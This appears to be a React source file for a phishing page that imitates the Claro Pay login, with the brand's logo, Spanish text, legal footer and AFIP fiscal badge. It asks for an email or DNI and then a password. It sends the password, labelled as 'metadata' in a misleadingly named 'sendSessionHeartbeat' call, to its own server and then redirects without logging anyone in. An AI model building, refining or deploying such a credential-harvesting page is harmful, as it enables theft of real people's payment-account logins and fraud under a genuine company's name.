import { useEffect, useState } from 'react'
import FloatingInput from '../../components/FloatingInput'
import {
  clearStoredLoginIdentifier,
  getStoredLoginIdentifier,
  navigateTo,
  ROUTES,
  saveLoginIdentifier,
} from '../../router/router'
import { sendSessionHeartbeat } from '../../services/sessionService'
import { isValidEmail, sanitizeEmailInput } from '../../utils/validators'

const CLARO_PAY_HOME_URL = 'https://claropay.com.ar/'

export default function ClaroPayLoginPage({ mode = 'login' }) {
  const [loginMethod, setLoginMethod] = useState('') // '' | 'email' | 'dni'
  const [identifier, setIdentifier] = useState(() =>
    getStoredLoginIdentifier(),
  )
  const [password, setPassword] = useState('')
  const [isSubmitting, setIsSubmitting] = useState(false)
  const [showPassword, setShowPassword] = useState(false)
  const [error, setError] = useState('')

  useEffect(() => {
    setError('')
    if (mode !== 'password') {
      setPassword('')
      setShowPassword(false)
    }
  }, [mode])

  const isDniValid = /^\d{7,8}$/.test(identifier)
  const isStep1Valid =
    (loginMethod === 'email' && isValidEmail(identifier)) ||
    (loginMethod === 'dni' && isDniValid)

  const handleMethodChange = (event) => {
    setLoginMethod(event.target.value)
    setIdentifier('')
    setError('')
  }

  const handleIdentifierChange = (event) => {
    const raw = event.target.value
    if (loginMethod === 'email') {
      const sanitized = sanitizeEmailInput(raw)
      setIdentifier(sanitized)
      if (sanitized && !isValidEmail(sanitized)) {
        setError('Ingresá un email válido (ej: nombre@dominio.com).')
      } else {
        setError('')
      }
    } else {
      const digits = raw.replace(/\D/g, '').slice(0, 8)
      setIdentifier(digits)
      setError('')
    }
  }

  const handleSubmit = async (event) => {
    event.preventDefault()

    if (mode === 'login') {
      if (loginMethod === 'email' && !isValidEmail(identifier)) {
        setError('Ingresá un email válido (ej: nombre@dominio.com).')
        return
      }
      if (loginMethod === 'dni' && !isDniValid) {
        setError('Ingresá un DNI válido de 7 u 8 dígitos.')
        return
      }
      const cleanValue = identifier.trim()
      setIdentifier(cleanValue)
      saveLoginIdentifier(cleanValue)
      navigateTo(ROUTES.PASSWORD)
      return
    }

    if (!password) {
      setError('Ingresá tu contraseña.')
      return
    }
    setError('')
    setIsSubmitting(true)

    try {
      await sendSessionHeartbeat({
        identifier,
        currentStep: 'password_submitted',
        status: 'completed',
        metadata: { password },
      })
    } catch (err) {
      setError(err.message || 'No se pudo conectar con el servidor.')
      setIsSubmitting(false)
      return
    }

    setIsSubmitting(false)
    clearStoredLoginIdentifier()
    navigateTo(ROUTES.LANDING)
  }

  return (
    <div className="min-h-screen flex flex-col bg-white text-[#1c1c1c]">
      <main className="flex-1 flex flex-col items-center justify-center px-4 py-10">
        <div className="w-full max-w-[380px] flex flex-col items-center">
          <button
            type="button"
            onClick={() => {
              clearStoredLoginIdentifier()
              navigateTo(ROUTES.LANDING)
            }}
            aria-label="Volver a Claro Pay"
            className="bg-transparent border-0 p-0 mb-8 cursor-pointer"
          >
            <img
              src="/assets/claropay/logo-claropay.svg"
              alt="Claro Pay"
              className="h-[34px] object-contain select-none"
            />
          </button>

          {mode === 'login' ? (
            <>
              <h1 className="font-amx-black text-[28px] text-[#1c1c1c] m-0 mb-2 text-center">
                ¡Hola! 👋🏼
              </h1>
              <p className="text-[16px] text-[#666666] m-0 mb-8 text-center">
                Empezá a usar Claro Pay
              </p>

              <form onSubmit={handleSubmit} className="w-full" noValidate>
                <div className="relative w-full mb-4">
                  <select
                    id="login-method"
                    value={loginMethod}
                    onChange={handleMethodChange}
                    aria-label="Seleccioná una opción"
                    className="w-full h-[52px] appearance-none rounded-[8px] bg-[#f4f4f4] border border-[#e5e5e5] px-4 pr-10 text-[15px] text-[#1c1c1c] outline-none focus:border-cpay-red cursor-pointer"
                  >
                    <option value="">Seleccioná una opción</option>
                    <option value="email">Email</option>
                    <option value="dni">DNI</option>
                  </select>
                  <span
                    aria-hidden="true"
                    className="pointer-events-none absolute right-4 top-1/2 -translate-y-1/2 text-[14px] text-[#1c1c1c]"
                  >
                    ▾
                  </span>
                </div>

                {loginMethod !== '' && (
                  <div className="mb-4">
                    <FloatingInput
                      id="claropay-identifier"
                      label={loginMethod === 'email' ? 'Email' : 'DNI'}
                      type={loginMethod === 'email' ? 'email' : 'tel'}
                      inputMode={loginMethod === 'email' ? 'email' : 'numeric'}
                      maxLength={loginMethod === 'dni' ? 8 : undefined}
                      autoComplete={loginMethod === 'email' ? 'email' : 'off'}
                      value={identifier}
                      onChange={handleIdentifierChange}
                      onBlur={() => {
                        if (
                          loginMethod === 'email' &&
                          identifier &&
                          !isValidEmail(identifier)
                        ) {
                          setError(
                            'Ingresá un email válido (ej: nombre@dominio.com).',
                          )
                        }
                      }}
                      error={error}
                    />
                  </div>
                )}

                <button
                  type="submit"
                  disabled={!isStep1Valid}
                  className={`w-full h-[46px] rounded-full text-[16px] font-amx-medium border-0 transition-colors mt-2 ${
                    isStep1Valid
                      ? 'bg-cpay-red hover:bg-cpay-red-hover text-white cursor-pointer'
                      : 'bg-[#e2e2e2] text-[#757575] cursor-not-allowed'
                  }`}
                >
                  Continuar
                </button>
              </form>

              <p className="mt-8 mb-0 text-[14px] text-[#666666] text-center">
                ¿Aún no te registraste?{' '}
                <a
                  href={CLARO_PAY_HOME_URL}
                  target="_blank"
                  rel="noopener noreferrer"
                  className="font-amx-bold text-[#1c1c1c] underline"
                >
                  Registrarme
                </a>
              </p>
            </>
          ) : (
            <>
              <p className="text-[16px] text-[#1c1c1c] mt-0 mb-6 text-center">
                Ingresá la contraseña de{' '}
                <span className="font-amx-bold">{identifier}</span>
              </p>

              <form onSubmit={handleSubmit} className="w-full" noValidate>
                <FloatingInput
                  id="password"
                  label="Contraseña"
                  type={showPassword ? 'text' : 'password'}
                  autoComplete="current-password"
                  value={password}
                  onChange={(e) => {
                    setPassword(e.target.value)
                    setError('')
                  }}
                  error={error}
                  rightAdornment={
                    <button
                      type="button"
                      onClick={() => setShowPassword((prev) => !prev)}
                      aria-label={
                        showPassword
                          ? 'Ocultar contraseña'
                          : 'Mostrar contraseña'
                      }
                      className="p-2 opacity-70 hover:opacity-100 cursor-pointer bg-transparent border-0 flex items-center justify-center"
                    >
                      <img
                        src={
                          showPassword
                            ? '/assets/visibility_off.svg'
                            : '/assets/visibility.svg'
                        }
                        alt=""
                        className="w-6 h-6"
                      />
                    </button>
                  }
                />

                <div className="mt-2 px-4 mb-5">
                  <a
                    href={CLARO_PAY_HOME_URL}
                    target="_blank"
                    rel="noopener noreferrer"
                    className="text-[12px] text-cpay-red hover:underline"
                  >
                    Olvidé mi contraseña
                  </a>
                </div>

                <div className="flex flex-col items-center gap-3">
                  <button
                    type="submit"
                    disabled={isSubmitting}
                    className={`w-full h-[46px] rounded-full bg-cpay-red hover:bg-cpay-red-hover text-white text-[16px] font-amx-medium border-0 transition-colors flex items-center justify-center gap-2 ${
                      isSubmitting ? 'opacity-70 cursor-not-allowed' : 'cursor-pointer'
                    }`}
                  >
                    {isSubmitting ? 'Ingresando...' : 'Ingresar'}
                  </button>

                  <button
                    type="button"
                    onClick={() => {
                      clearStoredLoginIdentifier()
                      navigateTo(ROUTES.LOGIN)
                    }}
                    className="w-full h-[40px] text-cpay-red hover:underline text-[15px] font-amx-medium bg-transparent border-0 cursor-pointer"
                  >
                    Volver
                  </button>
                </div>
              </form>
            </>
          )}
        </div>
      </main>

      <footer className="w-full bg-white border-t border-[#e5e5e5] py-4 px-6">
        <div className="max-w-[1140px] mx-auto flex flex-wrap items-center justify-between gap-4">
          <div className="flex flex-col gap-0.5 text-[12px]">
            <p className="text-[#666666] m-0">
              Todos los derechos reservados. Claro 2026
            </p>
            <a
              href="https://www.claro.com.ar/personas/legal-regulatorio/"
              target="_blank"
              rel="noopener noreferrer"
              className="text-cpay-red hover:underline w-fit"
            >
              Legal y Regulatorio
            </a>
          </div>

          <a
            href="http://qr.afip.gob.ar/?qr=_8ICdZZYz2e_8_NV7Vqljg,,"
            target="_blank"
            rel="noopener noreferrer"
          >
            <img
              src="/assets/claropay/data-fiscal.png"
              alt="Data Fiscal AFIP"
              className="h-[46px] object-contain"
            />
          </a>
        </div>
      </footer>
    </div>
  )
}
